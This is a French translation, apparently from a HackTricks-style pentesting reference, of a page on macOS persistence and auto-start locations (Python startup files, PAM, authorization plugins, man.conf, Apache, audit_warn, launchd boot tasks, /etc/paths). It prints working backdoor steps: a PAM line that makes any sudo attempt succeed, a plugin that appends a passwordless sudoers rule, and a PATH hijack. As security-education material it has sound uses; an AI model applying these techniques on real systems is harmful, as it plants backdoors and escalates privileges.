- Les valeurs par défaut effectives propres à chaque utilisateur peuvent apparaître dans **`~/Library/Preferences/com.apple.LaunchServices/com.apple.launchservices.secure.plist`** (tableau `LSHandlers`). L’API prise en charge par Apple pour choisir le gestionnaire par défaut d’un schéma d’URL est `LSSetDefaultHandlerForURLScheme` ; modifier directement ce plist n’est ni une méthode d’enregistrement documentée ni une méthode de mise à jour du cache.

#### <span class="translation-source-anchor" id="description--exploitation-21"></span>Description et exploitation

Launch Services récupère les déclarations de schémas d’URL et de documents à partir du fichier `Info.plist` d’une app enregistrée. [Le guide d’enregistrement d’Apple](https://developer.apple.com/library/archive/documentation/Carbon/Conceptual/LaunchServicesConcepts/LSCTasks/LSCTasks.html) indique que l’enregistrement peut avoir lieu lorsque le Finder découvre l’app, au démarrage ou à l’ouverture de session, ou par le biais d’une API d’enregistrement explicite ; déposer simplement une app quelque part ne déclenche pas nécessairement son enregistrement immédiat. Après l’enregistrement, l’ouverture d’une URL ou d’un document correspondant peut lancer l’app gestionnaire sélectionnée, sous réserve du choix de gestionnaire par défaut de l’utilisateur et des contrôles habituels de lancement de macOS. L’API prise en charge `LSSetDefaultHandlerForURLScheme` modifie le gestionnaire d’URL préféré de l’utilisateur ; elle ne permet pas d’exécuter automatiquement une app qui vient d’être déposée.<sup>[[52]](#references)</sup>

```bash
# Inspect known handlers without registering an app or changing defaults
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -dump | grep -A3 "scheme:"
```

Aucune app n’a été enregistrée et aucune préférence de gestionnaire n’a été modifiée sur le Mac de recherche sous macOS 26.5.2. Pour tester un véritable gestionnaire, utilisez un compte utilisateur jetable, enregistrez une app qui ne fait que créer un marqueur avec un schéma unique, invoquez son URL, puis supprimez l’app et son enregistrement.

Pour approfondir l’énumération et l’exploitation des gestionnaires d’extensions de fichiers et de schémas d’URL, consultez :

{{#ref}}
macos-security-and-privilege-escalation/macos-file-extension-apps.md
{{#endref}}

<a id="python-startup-files-pth--usercustomize--sitecustomize"></a>

### <span class="translation-source-anchor" id="python-startup-files-pth--start--usercustomize--sitecustomize"></span>Fichiers de démarrage Python (`.pth` / `.start` / `usercustomize` / `sitecustomize`)

Compte rendu : [https://docs.python.org/3/library/site.html](https://docs.python.org/3/library/site.html)<sup>[[56]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - S’exécute au démarrage de l’interpréteur Python concerné lorsque le répertoire site est activé ; ce déclencheur ne s’applique pas universellement à tous les environnements virtuels, compilations de Python ou paramètres de démarrage
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)
  - S’exécute avec les privilèges et les autorisations TCC du processus qui a lancé l’interpréteur

#### <span class="translation-source-anchor" id="location-30"></span>Emplacement

- **`$(python3 -m site --user-site)/*.pth`** (compilations avec framework macOS : `~/Library/Python/<X.Y>/lib/python/site-packages/`)
  - Aucun accès root requis (inscriptible par l’utilisateur)
  - **Déclencheur** : démarrage de cette compilation de Python avec son site utilisateur activé ; le module `site` traite les fichiers `.pth` dans les répertoires de site actifs
- **`<site-packages>/*.start`** (Python 3.15 et versions ultérieures ; répertoire de site utilisateur ou de l’interpréteur)
  - **Déclencheur** : démarrage d’un interpréteur qui inclut le répertoire et charge `site`.<sup>[[58]](#references)[[59]](#references)</sup>
- **`<user-site>/usercustomize.py`**
  - Aucun accès root requis
  - **Déclencheur** : démarrage avec le site utilisateur activé (importation automatique par `site`)
- **`<prefix>/site-packages/sitecustomize.py`** (par ex. `/opt/homebrew/lib/python3.13/site-packages/`, ou chemins système)
  - Un accès root/administrateur peut être requis selon l’emplacement de l’interpréteur
  - **Déclencheur** : démarrage d’un interpréteur qui inclut ce répertoire de site

#### <span class="translation-source-anchor" id="description--exploitation-22"></span>Description et exploitation

Au démarrage, Python importe normalement `site` et parcourt ses répertoires `site-packages` actifs à la recherche de fichiers `.pth`. En plus d’ajouter des chemins, une ligne `.pth` commençant par `import ` exécute du code Python même si le module nommé n’est jamais utilisé autrement. Python tente également d’importer `sitecustomize` et, **lorsque le site utilisateur est activé**, `usercustomize`.<sup>[[56]](#references)</sup> Le déclencheur est le démarrage ultérieur d’un interpréteur qui détecte le répertoire modifié. `-S` désactive le traitement par `site` ; `-s`, `-I` ou `PYTHONNOUSERSITE` désactivent les variantes du **site utilisateur** . `-I` ne désactive généralement pas un `sitecustomize` global. Les environnements virtuels peuvent également exclure le site utilisateur. Vérifiez `python3 -m site` pour l’interpréteur concerné.

À partir de **Python 3.15**, un répertoire de site peut également contenir `<name>.start` avec un point d’entrée `pkg.mod:callable`. Le module site importe ce module et appelle la fonction sans argument au démarrage de l’interpréteur, même si l’application n’importe jamais le paquet. Par exemple, un fichier `foo.start` contenant `foo.submod:initialize` appelle `foo.submod.initialize()` avant l’exécution du code utilisateur. Un paquet ou un acteur capable d’écrire dans un répertoire de site actif peut exploiter ce mécanisme de démarrage ; il ne se limite pas à macOS. Lorsque `foo.start` accompagne `foo.pth`, Python 3.15 et versions ultérieures ignorent les lignes d’importation du fichier `.pth` au profit de l’entrée `.start`, tandis que les interpréteurs plus anciens ignorent `.start` et exécutent toujours la ligne `.pth`. Cette différence de version est importante lors du test d’une wheel sur plusieurs interpréteurs.<sup>[[58]](#references)[[59]](#references)[[60]](#references)</sup>

La preuve de concept suivante a été exécutée sous macOS 26.5.2. `PYTHONUSERBASE` déplace le site utilisateur dans un répertoire temporaire pour ce test ; aucun véritable site utilisateur n’est modifié :

```python
import os, pathlib, subprocess, tempfile

with tempfile.TemporaryDirectory(prefix='ht-python-site-') as root:
    env = os.environ.copy()
    env['PYTHONUSERBASE'] = root
    env.pop('PYTHONNOUSERSITE', None)
    user_site = pathlib.Path(subprocess.check_output(
        ['python3', '-m', 'site', '--user-site'], env=env, text=True
    ).strip())
    user_site.mkdir(parents=True)
    pth_marker = pathlib.Path(root) / 'pth.marker'
    user_marker = pathlib.Path(root) / 'user.marker'
    (user_site / 'ht_probe.pth').write_text(
        'import pathlib; pathlib.Path(' + repr(str(pth_marker)) + ').touch()\n'
    )
    (user_site / 'usercustomize.py').write_text(
        'import pathlib; pathlib.Path(' + repr(str(user_marker)) + ').touch()\n'
    )
    subprocess.run(['python3', '-c', 'pass'], env=env, check=True)
    print('pth:', pth_marker.exists(), 'usercustomize:', user_marker.exists())
```

Les deux marqueurs sont apparus. Dans ce test, répéter l’opération avec `-s`, `-I` ou `-S` a empêché l’apparition des deux marqueurs du **site utilisateur** . Le cas de `sitecustomize` dans un répertoire de site global n’a pas été testé.

## <span class="translation-source-anchor" id="root-sandbox-bypass"></span>Contournement du bac à sable avec privilèges root

> [!TIP]
> Vous trouverez ici des emplacements de démarrage utiles pour le **contournement du bac à sable** , qui permet d’exécuter simplement quelque chose en **l’écrivant dans un fichier** avec les privilèges **root** et/ou en remplissant d’autres **conditions étranges.**

### <span class="translation-source-anchor" id="periodic"></span>Périodique

> [!CAUTION]
> **Mécanisme historique :** sur la machine de test macOS 26.5.2, `/usr/sbin/periodic`, `/etc/defaults/periodic.conf`, `/etc/periodic` et les agents de lancement `com.apple.periodic-*` sont absents. Ne partez pas du principe que la création de `/etc/periodic` sur un système actuel planifiera l’exécution de son contenu. Avant d’utiliser l’exemple ci-dessous, vérifiez que la commande existe et qu’un ordonnanceur est activé sur la version cible.

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0019/](https://theevilbit.github.io/beyond/beyond_0019/)<sup>[[27]](#references)</sup>

- Utile pour contourner le bac à sable : [🟠](https://emojipedia.org/large-orange-circle)
  - Mais les privilèges root sont nécessaires
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-31"></span>Emplacement

- `/etc/periodic/daily`, `/etc/periodic/weekly`, `/etc/periodic/monthly`, `/usr/local/etc/periodic`
  - Privilèges root requis
  - **Déclencheur** : à l’heure prévue
- `/etc/daily.local`, `/etc/weekly.local` ou `/etc/monthly.local`
  - Privilèges root requis
  - **Déclencheur** : à l’heure prévue

#### <span class="translation-source-anchor" id="description--exploitation-23"></span>Description et exploitation

Sur les anciennes versions, les scripts périodiques (**`/etc/periodic`**) étaient planifiés par des **agents de lancement** dans `/System/Library/LaunchDaemons/com.apple.periodic*`. À partir de macOS Big Sur 11.5, l’exécuteur périodique lançait les scripts des répertoires périodiques en tant que **propriétaire de chaque fichier**, ce qui a fermé une ancienne voie d’élévation de privilèges.<sup>[[27]](#references)</sup> Les commandes et listes de répertoires ci-dessous sont des résultats historiques, et non ceux d’un test sous macOS 26.5.2.

```bash
# Launch daemons that will execute the periodic scripts
ls -l /System/Library/LaunchDaemons/com.apple.periodic*
-rw-r--r--  1 root  wheel  887 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-daily.plist
-rw-r--r--  1 root  wheel  895 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-monthly.plist
-rw-r--r--  1 root  wheel  891 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-weekly.plist

# The scripts located in their locations
ls -lR /etc/periodic
total 0
drwxr-xr-x  11 root  wheel  352 May 13 00:29 daily
drwxr-xr-x   5 root  wheel  160 May 13 00:29 monthly
drwxr-xr-x   3 root  wheel   96 May 13 00:29 weekly

/etc/periodic/daily:
total 72
-rwxr-xr-x  1 root  wheel  1642 May 13 00:29 110.clean-tmps
-rwxr-xr-x  1 root  wheel   695 May 13 00:29 130.clean-msgs
[...]

/etc/periodic/monthly:
total 24
-rwxr-xr-x  1 root  wheel   888 May 13 00:29 199.rotate-fax
-rwxr-xr-x  1 root  wheel  1010 May 13 00:29 200.accounting
-rwxr-xr-x  1 root  wheel   606 May 13 00:29 999.local

/etc/periodic/weekly:
total 8
-rwxr-xr-x  1 root  wheel  620 May 13 00:29 999.local
```

D’autres scripts périodiques sont indiqués dans **`/etc/defaults/periodic.conf`** et seront exécutés :

```bash
grep "Local scripts" /etc/defaults/periodic.conf
daily_local="/etc/daily.local"				# Local scripts
weekly_local="/etc/weekly.local"			# Local scripts
monthly_local="/etc/monthly.local"			# Local scripts
```

Sur les anciens systèmes où `periodic` et ses agents de lancement étaient installés et activés, `/etc/daily.local`, `/etc/weekly.local` et `/etc/monthly.local` constituaient des chemins d’exécution supplémentaires. Voici une vérification sans risque, en lecture seule :

```bash
test -x /usr/sbin/periodic && ls /System/Library/LaunchDaemons/com.apple.periodic-*.plist
```

> [!WARNING]
> La règle fondée sur le propriétaire s’appliquait aux scripts placés directement dans les répertoires périodiques. L’ancien wrapper `999.local` incluait `/etc/daily.local`, `/etc/weekly.local` ou `/etc/monthly.local` sans effectuer cette même vérification du propriétaire ; lorsque l’ordonnanceur s’exécutait avec les privilèges root, ces fichiers locaux s’exécutaient eux aussi avec les privilèges root. Cette distinction et le changement apporté dans Big Sur 11.5 sont documentés dans la [recherche originale](https://theevilbit.github.io/beyond/beyond_0019/). Aucun de ces chemins ne doit être considéré comme actif en l’absence de `periodic`.

### PAM

Article : [Linux Hacktricks PAM](../linux-hardening/software-information/pam-pluggable-authentication-modules.md)\
Article : [https://theevilbit.github.io/beyond/beyond_0005/](https://theevilbit.github.io/beyond/beyond_0005/)<sup>[[28]](#references)</sup>

- Utile pour contourner le bac à sable : [🟠](https://emojipedia.org/large-orange-circle)
  - Mais vous devez être root
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-32"></span>Emplacement

- Root toujours requis

#### <span class="translation-source-anchor" id="description--exploitation-24"></span>Description et exploitation

Comme PAM est davantage axé sur la **persistance** et les logiciels malveillants que sur l’exécution facile dans macOS, cet article ne fournira pas d’explication détaillée ; **consultez les articles pour mieux comprendre cette technique**.<sup>[[28]](#references)</sup>

Vérifiez les modules PAM avec :

```bash
ls -l /etc/pam.d
```

Une technique de persistance/d’élévation de privilèges exploitant PAM consiste simplement à modifier le module /etc/pam.d/sudo en ajoutant au début la ligne :

```bash
auth       sufficient     pam_permit.so
```

Cela **ressemblera à** quelque chose comme ceci :

```bash
# sudo: auth account password session
auth       sufficient     pam_permit.so
auth       include        sudo_local
auth       sufficient     pam_smartcard.so
auth       required       pam_opendirectory.so
account    required       pam_permit.so
password   required       pam_deny.so
session    required       pam_permit.so
```

Et donc, toute tentative d’utiliser **`sudo` fonctionnera**.

> [!CAUTION]
> Notez que ce répertoire est protégé par TCC ; il est donc très probable que l’utilisateur reçoive une demande d’autorisation d’accès.

Un autre bon exemple est su, où l’on peut voir qu’il est également possible de transmettre des paramètres aux modules PAM (et vous pourriez aussi installer une porte dérobée dans ce fichier) :

```bash
cat /etc/pam.d/su
# su: auth account session
auth       sufficient     pam_rootok.so
auth       required       pam_opendirectory.so
account    required       pam_group.so no_warn group=admin,wheel ruser root_only fail_safe
account    required       pam_opendirectory.so no_check_shell
password   required       pam_opendirectory.so
session    required       pam_launchd.so
```

### <span class="translation-source-anchor" id="authorization-plugins"></span>Modules d’autorisation

Article : [https://theevilbit.github.io/beyond/beyond_0028/](https://theevilbit.github.io/beyond/beyond_0028/)<sup>[[29]](#references)</sup>\
Article : [https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)<sup>[[30]](#references)</sup>

- Utile pour contourner le bac à sable : [🟠](https://emojipedia.org/large-orange-circle)
  - Mais vous devez être root et effectuer des configurations supplémentaires
- Contournement de TCC : ???

#### <span class="translation-source-anchor" id="location-33"></span>Emplacement

- `/Library/Security/SecurityAgentPlugins/`
  - Droits root requis
  - Il faut également configurer la base de données d’autorisation pour qu’elle utilise le plug-in

#### <span class="translation-source-anchor" id="description--exploitation-25"></span>Description et exploitation

Vous pouvez créer un plug-in d’autorisation qui sera exécuté lorsqu’un utilisateur se connecte afin de maintenir la persistance. Pour en savoir plus sur la création de ce type de plug-in, consultez les articles précédents (et soyez prudent : un plug-in mal écrit peut vous bloquer l’accès et vous devrez nettoyer votre Mac depuis le mode de récupération).<sup>[[29]](#references)[[30]](#references)</sup>

```objectivec
// Compile the code and create a real bundle
// gcc -bundle -framework Foundation main.m -o CustomAuth
// mkdir -p CustomAuth.bundle/Contents/MacOS
// mv CustomAuth CustomAuth.bundle/Contents/MacOS/

#import <Foundation/Foundation.h>

__attribute__((constructor)) static void run()
{
    NSLog(@"%@", @"[+] Custom Authorization Plugin was loaded");
    system("echo \"%staff ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers");
}
```

**Déplacez** le bundle vers l’emplacement où il sera chargé :

```bash
cp -r CustomAuth.bundle /Library/Security/SecurityAgentPlugins/
```

Enfin, ajoutez la **règle** pour charger ce plug-in :

```bash
cat > /tmp/rule.plist <<EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
            <key>class</key>
            <string>evaluate-mechanisms</string>
            <key>mechanisms</key>
            <array>
                <string>CustomAuth:login,privileged</string>
            </array>
        </dict>
</plist>
EOF

security authorizationdb write com.asdf.asdf < /tmp/rule.plist
```

**`evaluate-mechanisms`** indique au framework d’autorisation qu’il devra **appeler un mécanisme externe pour l’autorisation**. De plus, **`privileged`** fera en sorte qu’il soit exécuté par root.

Déclenchez-le avec :

```bash
security authorize com.asdf.asdf
```

Le **groupe staff devrait alors disposer d’un accès sudo** (lisez `/etc/sudoers` pour le confirmer).

### Man.conf

Article : [https://theevilbit.github.io/beyond/beyond_0030/](https://theevilbit.github.io/beyond/beyond_0030/)<sup>[[31]](#references)</sup>

- Utile pour contourner le bac à sable : [🟠](https://emojipedia.org/large-orange-circle)
  - Mais vous devez être root et l’utilisateur doit utiliser man
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-34"></span>Emplacement

- **`/private/etc/man.conf`**
  - Droits root requis
  - **`/private/etc/man.conf`** : à chaque utilisation de man

#### <span class="translation-source-anchor" id="description--exploit-3"></span>Description et exploitation

Le fichier de configuration **`/private/etc/man.conf`** indique le binaire ou le script à utiliser pour ouvrir les fichiers de documentation man. Le chemin vers l’exécutable peut donc être modifié afin qu’une porte dérobée s’exécute chaque fois que l’utilisateur utilise man pour consulter de la documentation.<sup>[[31]](#references)</sup>

Par exemple, définissez ceci dans **`/private/etc/man.conf`** :

```
MANPAGER /tmp/view
```

Puis créez `/tmp/view` ainsi :

```bash
#!/bin/zsh

touch /tmp/manconf

/usr/bin/less -s
```

### Apache2

**Article** : [https://theevilbit.github.io/beyond/beyond_0025/](https://theevilbit.github.io/beyond/beyond_0025/)<sup>[[32]](#references)</sup>

- Utile pour contourner le bac à sable : [🟠](https://emojipedia.org/large-orange-circle)
  - Mais vous devez être root et Apache doit être en cours d’exécution
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)
  - Httpd ne dispose pas de droits d’accès

#### <span class="translation-source-anchor" id="location-35"></span>Emplacement

- **`/etc/apache2/httpd.conf`**
  - Droits root requis
  - Déclencheur : au démarrage d’Apache2

#### <span class="translation-source-anchor" id="description--exploit-4"></span>Description et exploitation

Vous pouvez indiquer dans `/etc/apache2/httpd.conf` de charger un module en ajoutant une ligne telle que :<sup>[[32]](#references)</sup>

```bash
LoadModule my_custom_module /Users/Shared/example.dylib "My Signature Authority"
```

De cette façon, votre module compilé sera chargé par Apache. Le seul hic, c’est que vous devez soit le **signer avec un certificat Apple valide**, soit **ajouter un nouveau certificat de confiance** au système et le **signer** avec celui-ci.

Ensuite, si nécessaire, pour vous assurer que le serveur démarre, vous pouvez exécuter :

```bash
sudo launchctl load -w /System/Library/LaunchDaemons/org.apache.httpd.plist
```

Exemple de code pour le dylib :

```objectivec
#include <stdio.h>
#include <syslog.h>

__attribute__((constructor))
static void myconstructor(int argc, const char **argv)
{
     printf("[+] dylib constructor called from %s\n", argv[0]);
     syslog(LOG_ERR, "[+] dylib constructor called from %s\n", argv[0]);
}
```

### <span class="translation-source-anchor" id="bsm-audit-framework"></span>Cadre d’audit BSM

Article : [https://theevilbit.github.io/beyond/beyond_0031/](https://theevilbit.github.io/beyond/beyond_0031/)<sup>[[33]](#references)</sup>

- Utile pour contourner le bac à sable : [🟠](https://emojipedia.org/large-orange-circle)
  - Mais vous devez être root, auditd doit être en cours d’exécution et provoquer un avertissement
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-36"></span>Emplacement

- **`/etc/security/audit_warn`**
  - Droits root requis
  - **Déclencheur** : lorsqu’auditd détecte un avertissement

#### <span class="translation-source-anchor" id="description--exploit-5"></span>Description et exploitation

Chaque fois qu’auditd détecte un avertissement, le script **`/etc/security/audit_warn`** est **exécuté**. Vous pouvez donc y ajouter votre charge utile.<sup>[[33]](#references)</sup>

```bash
echo "touch /tmp/auditd_warn" >> /etc/security/audit_warn
```

Vous pouvez provoquer un avertissement avec `sudo audit -n`.

### <span class="translation-source-anchor" id="startup-items"></span>Éléments de démarrage

> [!CAUTION] > **Cette fonctionnalité est obsolète ; ces répertoires devraient donc être vides.**

Le **StartupItem** est un répertoire qui doit se trouver dans `/Library/StartupItems/` ou `/System/Library/StartupItems/`. Une fois ce répertoire créé, il doit contenir deux fichiers spécifiques :

1. Un **script rc** : un script shell exécuté au démarrage.
2. Un **fichier plist**, nommé précisément `StartupParameters.plist`, qui contient divers paramètres de configuration.

Assurez-vous que le script rc et le fichier `StartupParameters.plist` sont correctement placés dans le répertoire **StartupItem** afin que le processus de démarrage puisse les reconnaître et les utiliser.

{{#tabs}}
{{#tab name="StartupParameters.plist"}}

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Description</key>
        <string>This is a description of this service</string>
    <key>OrderPreference</key>
        <string>None</string> <!--Other req services to execute before this -->
    <key>Provides</key>
    <array>
        <string>superservicename</string> <!--Name of the services provided by this file -->
    </array>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="superservicename"}}

```bash
#!/bin/sh
. /etc/rc.common

StartService(){
    touch /tmp/superservicestarted
}

StopService(){
    rm /tmp/superservicestarted
}

RestartService(){
    echo "Restarting"
}

RunService "$1"
```

{{#endtab}}
{{#endtabs}}

### ~~emond~~

> [!CAUTION]
> Je ne trouve pas ce composant dans macOS ; pour plus d’informations, consultez l’article.

Article : [https://theevilbit.github.io/beyond/beyond_0023/](https://theevilbit.github.io/beyond/beyond_0023/)<sup>[[34]](#references)</sup>

Introduit par Apple, **emond** est un mécanisme de journalisation qui semble peu développé, voire abandonné, mais qui reste accessible. Bien que ce service obscur ne soit pas particulièrement utile à un administrateur Mac, il pourrait servir de méthode de persistance discrète pour des acteurs malveillants, probablement sans être remarqué par la plupart des administrateurs macOS.<sup>[[34]](#references)</sup>

Pour ceux qui savent qu’il existe, toute utilisation malveillante de **emond** est facile à repérer. Le LaunchDaemon du système pour ce service recherche les scripts à exécuter dans un répertoire unique. Pour l’inspecter, vous pouvez utiliser la commande suivante :

```bash
ls -l /private/var/db/emondClients
```

### ~~XQuartz~~

Article : [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="location-37"></span>Emplacement

- **`/opt/X11/etc/X11/xinit/privileged_startx.d`**
  - Droits root requis
  - **Déclencheur** : avec XQuartz

#### <span class="translation-source-anchor" id="description--exploit-6"></span>Description et exploitation

XQuartz n’est **plus installé sous macOS** ; pour plus d’informations, consultez l’article.<sup>[[3]](#references)</sup>

### ~~kext~~

> [!CAUTION]
> L’installation d’un kext est si compliquée, même avec les droits root, qu’elle n’est pas considérée comme une technique pratique d’évasion du bac à sable ou de persistance, à moins de disposer d’un exploit.

#### <span class="translation-source-anchor" id="location-38"></span>Emplacement

Pour installer un KEXT comme élément de démarrage, il doit être **installé dans l’un des emplacements suivants** :

- `/System/Library/Extensions`
  - Fichiers KEXT intégrés au système d’exploitation OS X.
- `/Library/Extensions`
  - Fichiers KEXT installés par des logiciels tiers

Vous pouvez répertorier les fichiers kext actuellement chargés avec :

```bash
kextstat #List loaded kext
kextload /path/to/kext.kext #Load a new one based on path
kextload -b com.apple.driver.ExampleBundle #Load a new one based on path
kextunload /path/to/kext.kext
kextunload -b com.apple.driver.ExampleBundle
```

Pour plus d’informations sur les [**extensions du noyau, consultez cette section**](macos-security-and-privilege-escalation/mac-os-architecture/index.html#i-o-kit-drivers).

### ~~amstoold~~

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0029/](https://theevilbit.github.io/beyond/beyond_0029/)<sup>[[35]](#references)</sup>

#### <span class="translation-source-anchor" id="location-39"></span>Emplacement

- **`/usr/local/bin/amstoold`**
  - Droits root requis

#### <span class="translation-source-anchor" id="description--exploitation-26"></span>Description et exploitation

Il semble que le `plist` de `/System/Library/LaunchAgents/com.apple.amstoold.plist` utilisait ce binaire tout en exposant un service XPC… Le problème, c’est que le binaire n’existait pas. On pouvait donc placer quelque chose à cet emplacement et, lorsque le service XPC était appelé, votre binaire était exécuté.<sup>[[35]](#references)</sup>

Je ne trouve plus cela dans mon macOS.

### ~~xsanctl~~

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0015/](https://theevilbit.github.io/beyond/beyond_0015/)<sup>[[36]](#references)</sup>

#### <span class="translation-source-anchor" id="location-40"></span>Emplacement

- **`/Library/Preferences/Xsan/.xsanrc`**
  - Droits root requis
  - **Déclencheur** : lorsque le service est exécuté (rarement)

#### <span class="translation-source-anchor" id="description--exploit-7"></span>Description et exploitation

Apparemment, ce script est rarement exécuté et je n’ai même pas réussi à le trouver dans mon macOS. Pour en savoir plus, consultez le compte rendu.<sup>[[36]](#references)</sup>

### ~~/etc/rc.common~~

> [!CAUTION] > **Cette méthode ne fonctionne pas avec les versions modernes de macOS**

Il est également possible de placer ici des **commandes qui seront exécutées au démarrage.** Exemple de script rc.common normal :

```bash
#
# Common setup for startup scripts.
#
# Copyright 1998-2002 Apple Computer, Inc.
#

######################
# Configure the shell #
######################

#
# Be strict
#
#set -e
set -u

#
# Set command search path
#
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/libexec:/System/Library/CoreServices; export PATH

#
# Set the terminal mode
#
#if [ -x /usr/bin/tset ] && [ -f /usr/share/misc/termcap ]; then
#    TERM=$(tset - -Q); export TERM
#fi

###################
# Useful functions #
###################

#
# Determine if the network is up by looking for any non-loopback
# internet network interfaces.
#
CheckForNetwork()
{
    local test

    if [ -z "${NETWORKUP:=}" ]; then
	test=$(ifconfig -a inet 2>/dev/null | sed -n -e '/127.0.0.1/d' -e '/0.0.0.0/d' -e '/inet/p' | wc -l)
	if [ "${test}" -gt 0 ]; then
	    NETWORKUP="-YES-"
	else
	    NETWORKUP="-NO-"
	fi
    fi
}

alias ConsoleMessage=echo

#
# Process management
#
GetPID ()
{
    local program="$1"
    local pidfile="${PIDFILE:=/var/run/${program}.pid}"
    local     pid=""

    if [ -f "${pidfile}" ]; then
	pid=$(head -1 "${pidfile}")
	if ! kill -0 "${pid}" 2> /dev/null; then
	    echo "Bad pid file $pidfile; deleting."
	    pid=""
	    rm -f "${pidfile}"
	fi
    fi

    if [ -n "${pid}" ]; then
	echo "${pid}"
	return 0
    else
	return 1
    fi
}

#
# Generic action handler
#
RunService ()
{
    case $1 in
      start  ) StartService   ;;
      stop   ) StopService    ;;
      restart) RestartService ;;
      *      ) echo "$0: unknown argument: $1";;
    esac
}
```

### <span class="translation-source-anchor" id="launchd-boot-tasks"></span>Tâches de démarrage de launchd

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0034/](https://theevilbit.github.io/beyond/beyond_0034/)<sup>[[40]](#references)</sup>

- Utile pour contourner le bac à sable : [🔴](https://emojipedia.org/large-red-circle) (droits root requis)
- Droits root requis, ainsi qu’un **contournement de SIP** ou l’autorisation **`kTCCServiceSystemPolicySysAdminFiles`**/Accès complet au disque, selon le chemin

#### <span class="translation-source-anchor" id="location-41"></span>Emplacement

`launchd` intègre un plist dans sa section **`__TEXT,__config`** , qui décrit les premières « tâches de démarrage ». Plusieurs scripts/binaires de référence, qui **n’existent pas** par défaut, peuvent être créés par un attaquant :

- Ensemble de contournement de SIP : **`/Library/Apple/usr/libexec/finish_demo_restore`**, **`/private/var/install/shutdown_installer_tasks`**, **`/private/var/install/deferred_install`**
- Ensemble TCC/FDA : **`/etc/rc.server`**, **`/etc/rc.cdrom`**, **`/etc/rc.netboot`** (`rc.netboot` n’existe déjà que depuis Sequoia)

#### <span class="translation-source-anchor" id="description--exploitation-27"></span>Description et exploitation

Videz la table des tâches intégrée pour voir quels fichiers `launchd` exécutera et quelles clés sont prises en charge (`Program`, `ProgramArguments`, `PerformAfterUserspaceReboot`, `RequireSuccess`…) :

```bash
otool -X -s __TEXT __config /sbin/launchd | awk '{print $2 $3 $4 $5}' | \
  xxd -r -p | hexdump -v -e '1/4 "%08x"' -e '"\n"' | xxd -r -p
```

La création de l’un des fichiers référencés (par exemple `/etc/rc.server`) entraîne son exécution par `launchd` au prochain redémarrage (de l’espace utilisateur). Les entrées les plus utiles sont protégées par SIP ou nécessitent l’accès TCC SysAdminFiles/Full Disk Access ; cette technique requiert donc les privilèges root et un redémarrage.<sup>[[40]](#references)</sup>

### ~~NVRAM (`apple-trusted-trampoline`)~~

Article : [https://theevilbit.github.io/beyond/beyond_0035/](https://theevilbit.github.io/beyond/beyond_0035/)<sup>[[41]](#references)</sup>

La tâche de démarrage `rc.trampoline` exécute au démarrage un **binaire de la plateforme (signé par Apple)** stocké dans la variable NVRAM `apple-trusted-trampoline`, mais **uniquement lorsque l’argument de démarrage `rc.trampoline=1` est défini et que SIP est désactivé** (avec une limite de taille d’environ 390&nbsp;Ko et une contrainte de blocage/retour rapide). Comme cette méthode nécessite **les privilèges root, la désactivation de SIP et une charge utile signée par Apple**, elle est pratiquement inutilisable pour assurer une persistance dans le monde réel et n’est mentionnée ici que par souci d’exhaustivité.<sup>[[41]](#references)</sup>

### <span class="translation-source-anchor" id="etcpaths-and-etcpathsd-path-hijack"></span>/etc/paths et /etc/paths.d (détournement de PATH)

- Utile pour contourner le bac à sable : [🔴](https://emojipedia.org/large-red-circle) (écriture avec privilèges root requise)
- Privilèges root requis

#### <span class="translation-source-anchor" id="location-42"></span>Emplacement

- **`/etc/paths`** et **`/etc/paths.d/*`** — lus par **`path_helper`** (appelé depuis `/etc/zprofile`) pour construire le `PATH` par défaut à la connexion.

#### <span class="translation-source-anchor" id="description--exploitation-28"></span>Description et exploitation

Les deux appartiennent à root. Ajouter en tête un répertoire contrôlé par un attaquant (en modifiant `/etc/paths` ou en déposant un fichier dans `/etc/paths.d/`) fait apparaître ce répertoire au début du `PATH` de chaque nouveau shell de connexion, si bien qu’un binaire malveillant portant le nom d’une commande courante (`ls`, `git`, …) **prend le pas sur** le véritable binaire et s’exécute la prochaine fois que la victime lance cette commande.

```bash
# e.g. Homebrew already ships a /etc/paths.d entry; an attacker drops their own
echo "/private/tmp/evil" | sudo tee /etc/paths.d/00-evil
# -> /private/tmp/evil is prepended to PATH for new login shells
```

### <span class="translation-source-anchor" id="storagekitd-sip-bypass-cve-2024-44243"></span>Contournement de SIP par storagekitd (CVE-2024-44243)

Article : [https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)<sup>[[46]](#references)</sup>

